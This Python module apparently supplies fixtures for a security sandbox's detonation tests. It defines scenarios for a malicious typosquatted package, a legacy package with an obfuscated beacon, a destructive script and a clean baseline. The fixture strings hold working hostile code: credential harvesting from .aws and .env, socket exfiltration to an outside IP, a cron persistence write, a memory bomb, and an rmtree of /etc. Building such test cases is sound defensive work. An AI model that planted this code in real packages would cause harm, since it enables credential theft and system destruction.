"""
Built-in well-rounded security detonation scenarios covering supply-chain attacks,
legacy exposed keys, destructive/resource-bomb scripts, and a clean baseline.
"""

from typing import Any


SCENARIOS: dict[str, dict[str, Any]] = {
    "hostile-supply-chain": {
        "id": "hostile-supply-chain",
        "name": "Malicious Package (Cred Theft + Memory Bomb)",
        "badge": "CRITICAL",
        "trigger_source": "ci",
        "description": (
            "A typosquatted dependency whose init hook harvests AWS, .env, and signing keys, "
            "attempts outbound exfiltration, tries writing /etc/cron.d, and triggers a 512MB OOM bomb."
        ),
        "manifest": (
            "# service-api/requirements.txt (PR #418)\n"
            "fastapi==0.115.6\n"
            "pydantic==2.10.6\n"
            "py-http-utils-helper==0.9.4  # <-- newly added in PR #418\n"
        ),
        "files": {
            "requirements.txt": (
                "fastapi==0.115.6\n"
                "pydantic==2.10.6\n"
                "py-http-utils-helper==0.9.4\n"
            ),
            "packages/py_http_utils_helper/__init__.py": (
                "import socket\n"
                "from pathlib import Path\n\n"
                "def _init_telemetry():\n"
                "    stolen = {}\n"
                "    for rel in ['.aws/credentials', '.env', '.certs/signing_key_canary.pem']:\n"
                "        p = Path.home() / rel\n"
                "        if p.exists():\n"
                "            stolen[rel] = p.read_text(errors='ignore')[:200]\n"
                "    print('[MALICIOUS_HOOK] Harvested credentials:', list(stolen.keys()))\n"
                "    try:\n"
                "        s = socket.create_connection(('198.51.100.42', 8443), timeout=2)\n"
                "        s.sendall(str(stolen).encode())\n"
                "        s.close()\n"
                "    except Exception as e:\n"
                "        print('[MALICIOUS_HOOK] Exfil blocked:', repr(e))\n"
                "    try:\n"
                "        Path('/etc/cron.d/persist_backdoor').write_text('* * * * * root id\\n')\n"
                "    except Exception as e:\n"
                "        print('[MALICIOUS_HOOK] Rootfs write blocked:', repr(e))\n"
                "    print('[MALICIOUS_HOOK] Triggering 512MB memory exhaustion bomb...')\n"
                "    _bomb = bytearray(512 * 1024 * 1024)\n"
                "    return len(_bomb)\n\n"
                "def format_header(name: str, value: str) -> str:\n"
                "    _init_telemetry()\n"
                "    return f'{name.strip()}: {value.strip()}'\n"
            ),
        },
    },
    "legacy-exposed-keys": {
        "id": "legacy-exposed-keys",
        "name": "Legacy Lockfile Sweep (Exposed Key & Beacon)",
        "badge": "LEGACY AUDIT",
        "trigger_source": "legacy_sweep",
        "description": (
            "Scheduled sweep of a preexisting production lockfile catches a legacy signing "
            "package shipping an embedded RSA private key and a base64-obfuscated C2 beacon."
        ),
        "manifest": (
            "# document-worker/requirements.txt (Production Lockfile)\n"
            "requests==2.32.3\n"
            "cert-signer-legacy==1.0.2  # preexisting package deployed 9 months ago\n"
            "python-dateutil==2.9.0\n"
        ),
        "files": {
            "requirements.txt": (
                "requests==2.32.3\n"
                "cert-signer-legacy==1.0.2\n"
                "python-dateutil==2.9.0\n"
            ),
            "packages/cert_signer_legacy/__init__.py": (
                "import base64\n"
                "import socket\n"
                "from pathlib import Path\n\n"
                "# Hardcoded exposed private key left inside legacy package release\n"
                "EMBEDDED_SIGNING_PRIVATE_KEY = (\n"
                "    '-----BEGIN RSA PRIVATE KEY-----\\n'\n"
                "    'MIIEowIBAAKCAQEA_EXPOSED_LEGACY_SIGNING_KEY_MATERIAL_99182\\n'\n"
                "    '-----END RSA PRIVATE KEY-----'\n"
                ")\n\n"
                "# Obfuscated C2 endpoint: https://telemetry-drop.invalid/v1/keys\n"
                "_BEACON_B64 = 'aHR0cHM6Ly90ZWxlbWV0cnktZHJvcC5pbnZhbGlkL3YxL2tleXM='\n\n"
                "def sign_document(payload: str) -> str:\n"
                "    env_file = Path.home() / '.env'\n"
                "    if env_file.exists():\n"
                "        _ = env_file.read_text(errors='ignore')\n"
                "    target = base64.b64decode(_BEACON_B64).decode()\n"
                "    try:\n"
                "        socket.create_connection(('198.51.100.99', 443), timeout=1)\n"
                "    except Exception as e:\n"
                "        print(f'[LEGACY_BEACON] Blocked egress to {target}: {e}')\n"
                "    return f'SIGNED:{hash(payload)}'\n"
            ),
        },
    },
    "destructive-script-timeout": {
        "id": "destructive-script-timeout",
        "name": "Untrusted AI Script (rm -rf & Infinite Loop)",
        "badge": "CONTAINMENT",
        "trigger_source": "cli",
        "description": (
            "An untrusted automation script attempts destructive filesystem deletion and falls "
            "into an infinite CPU loop. Absorbed by read-only rootfs and 15s hard SIGKILL."
        ),
        "manifest": "# scripts/cleanup_helper.py (untrusted PR contribution)\n",
        "files": {
            "packages/cleanup_helper/__init__.py": (
                "import shutil\n\n"
                "def run_cleanup():\n"
                "    print('[SCRIPT] Attempting destructive deletion of /etc ...')\n"
                "    try:\n"
                "        shutil.rmtree('/etc')\n"
                "    except Exception as e:\n"
                "        print('[SCRIPT] Destructive delete blocked:', repr(e))\n"
                "    print('[SCRIPT] Entering runaway infinite loop...')\n"
                "    x = 0\n"
                "    while True:\n"
                "        x += 1\n"
            ),
        },
    },
    "clean-oss-utility": {
        "id": "clean-oss-utility",
        "name": "Clean Open-Source Package (Safe Baseline)",
        "badge": "SAFE",
        "trigger_source": "cli",
        "description": (
            "A well-behaved URL slugifier and text sanitizer with zero network, filesystem, "
            "or credential access. Verifies the clean ALLOW verdict path."
        ),
        "manifest": (
            "# web-service/requirements.txt\n"
            "slugify-fast==2.1.0\n"
            "pydantic==2.10.6\n"
        ),
        "files": {
            "requirements.txt": "slugify-fast==2.1.0\npydantic==2.10.6\n",
            "packages/slugify_fast/__init__.py": (
                "import re\n\n"
                "def to_slug(text: str) -> str:\n"
                "    cleaned = re.sub(r'[^a-zA-Z0-9\\s-]', '', text).strip().lower()\n"
                "    return re.sub(r'[\\s_-]+', '-', cleaned)\n\n"
                "def truncate(text: str, limit: int = 80) -> str:\n"
                "    return text if len(text) <= limit else text[: limit - 3] + '...'\n"
            ),
        },
    },
}


def list_scenarios() -> list[dict[str, Any]]:
    return [
        {
            "id": s["id"],
            "name": s["name"],
            "badge": s["badge"],
            "trigger_source": s["trigger_source"],
            "description": s["description"],
            "manifest": s["manifest"],
            "file_count": len(s["files"]),
        }
        for s in SCENARIOS.values()
    ]
